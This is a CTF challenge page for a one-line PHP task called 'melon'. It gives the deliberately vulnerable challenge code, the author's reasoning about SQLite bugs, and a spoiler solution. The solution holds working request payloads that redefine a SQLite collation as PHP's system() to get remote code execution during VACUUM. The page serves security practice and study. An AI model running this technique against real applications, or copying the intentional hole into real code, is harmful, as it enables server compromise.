### Summary
RCE with user-defined function in SQLite3

### Info
[Source code](../tree/master/2019/php/melon/)

```
<?=@($_=$_GET["🍈"])?(($🍈=new SQLite3($_["&"]))->{$_["+"]}(...$_["="])&&!$🍈->exec("VACUUM")):!highlight_file(__FILE__);
```

Solved: 0 / 32

* You can create a new SQLite3 object and execute an arbitrary method with any arguments
* The database will then be "vacuumed" before it closes

### Description
I was researching SQLite vulnerabilities and there was an interesting one called "[Magellan](https://blade.tencent.com/magellan/index_en.html)" discovered by Tencent. But the developer team suggests the vulnerability is unlikely to be triggered as it requires execution of arbitrary SQL with FTS3 enabled. Execution of arbitrary SQL sounds like SQL injection, so I looked for the common ways to RCE with SQLi (in PHP). Not surprisingly, outputting a webshell is popular, and loading an extension is disabled by default. 

I checked the [SQLite3 class](https://www.php.net/manual/en/class.sqlite3.php) documentation and found some interesting functions that support user-defined functions. How about we let the attacker to execute an arbitrary method with any arguments for the SQLite3 object? Apparently you have to execute two methods in the same connection to trigger the RCE (unless you are writing webshell). I tried different weird things like [auto-vacuum](https://www.sqlite.org/draft/pragma.html#pragma_auto_vacuum) but it didn't work as you need to commit a transaction to trigger vacuum, so you need two commands again. 

Of course it will be very interesting if the RCE is triggered when the database file is opened or closed. I am not a big fan of memory corruption so leave me alone with that. How to force the database to vacuum before it closes? The answer is: change the question - "Assume a can opener" - seems to be a lazy approach. That's why people complain CTFs (and maybe some vulnerabilities as well) are unrealistic and useless. From research perspective, it is still making some progress... 

### Official Solution
<details><summary>Spoiler alert</summary>

* Create a database file with a table with (not so) custom collation index with the command argument as contents
```
🍈[%26]=/tmp/z&🍈[%2B]=exec&🍈[%3d][0]=CREATE%20TABLE%20z(a);CREATE%20index%20x%20ON%20z(a%20COLLATE%20rtrim);INSERT%20INTO%20z%20VALUES("/checksec.sh"),("/checksec.sh");
```
* Open the database with the user-defined function
```
🍈[%26]=/tmp/z&🍈[%2B]=createCollation&🍈[%3d][0]=rtrim&🍈[%3d][1]=system
```
* When the `VACUUM` query is executed, the table will be reordered based on the index, so it executes `system("/checksec.sh")`
 
</details>

### Write-ups
No one plays